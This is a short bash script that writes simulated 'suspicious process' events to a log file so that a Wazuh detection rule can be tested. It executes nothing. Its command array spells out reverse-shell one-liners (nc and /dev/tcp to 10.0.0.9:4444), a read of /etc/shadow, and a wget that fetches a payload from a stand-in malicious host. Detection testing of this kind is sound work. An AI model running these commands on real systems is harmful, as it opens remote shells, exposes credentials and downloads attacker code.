#!/usr/bin/env bash
#
# Simulate execution of suspicious processes (reverse shells, recon tools).
#
# Emits SIMEVENT lines parsed by local_decoder.xml -> rule 100020. Nothing is
# actually executed; these are synthetic log entries describing attacker-like
# commands, safe to run anywhere.
#
# Usage: simulate-suspicious-process.sh
set -euo pipefail

LOG="${SIM_LOG:-/var/log/attack-sim/simulated.log}"
HOST="$(hostname)"
mkdir -p "$(dirname "$LOG")"

# A handful of classic "suspicious process" command lines.
declare -a CMDS=(
    'nc -e /bin/sh 10.0.0.9 4444'
    'bash -i >& /dev/tcp/10.0.0.9/4444 0>&1'
    'python3 -c "import socket,subprocess,os;..."'
    'whoami && id && cat /etc/shadow'
    'wget http://malicious.example/payload.sh -O /tmp/.x'
)

echo "[sim] emitting ${#CMDS[@]} suspicious-process events to $LOG"
for cmd in "${CMDS[@]}"; do
    ts="$(date '+%b %e %H:%M:%S')"
    echo "${ts} ${HOST} SIMEVENT suspicious_process cmd=\"${cmd}\" user=root" >> "$LOG"
    sleep 0.3
done

echo "[sim] done. Expect Wazuh rule 100020 (suspicious process executed)."
